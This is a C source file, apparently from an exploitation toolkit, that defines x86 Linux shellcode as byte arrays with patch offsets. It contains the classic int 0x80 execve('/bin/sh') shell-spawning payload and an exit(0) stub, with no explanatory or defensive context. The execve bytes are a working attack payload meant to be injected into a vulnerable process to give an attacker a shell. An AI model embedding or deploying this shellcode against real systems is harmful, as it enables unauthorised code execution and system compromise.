#include "payload.h"

static const unsigned char x86execvebytes[] = {
    0x31, 0xc0, 0x50, 0x68, 0x2f, 0x2f, 0x73, 0x68,
    0x68, 0x2f, 0x62, 0x69, 0x6e, 0x89, 0xe3, 0x50,
    0x53, 0x89, 0xe1, 0xb0, 0x0b, 0xcd, 0x80
};

static const struct offsetentry x86execveoffsets[] = {
    { "path", 9 },
    { "argv", 17 },
    { "syscall", 21 }
};

const struct payload payloadx86execve = {
    "x86",
    "execve",
    x86execvebytes,
    sizeof x86execvebytes,
    "execve /bin/sh via int 0x80, argv {path, NULL}",
    x86execveoffsets,
    sizeof x86execveoffsets / sizeof x86execveoffsets[0]
};

static const unsigned char x86exitbytes[] = {
    0x31, 0xc0, 0x31, 0xdb, 0x40, 0xcd, 0x80
};

static const struct offsetentry x86exitoffsets[] = {
    { "syscall", 4 }
};

const struct payload payloadx86exit = {
    "x86",
    "exit",
    x86exitbytes,
    sizeof x86exitbytes,
    "exit(0) via int 0x80",
    x86exitoffsets,
    sizeof x86exitoffsets / sizeof x86exitoffsets[0]
};
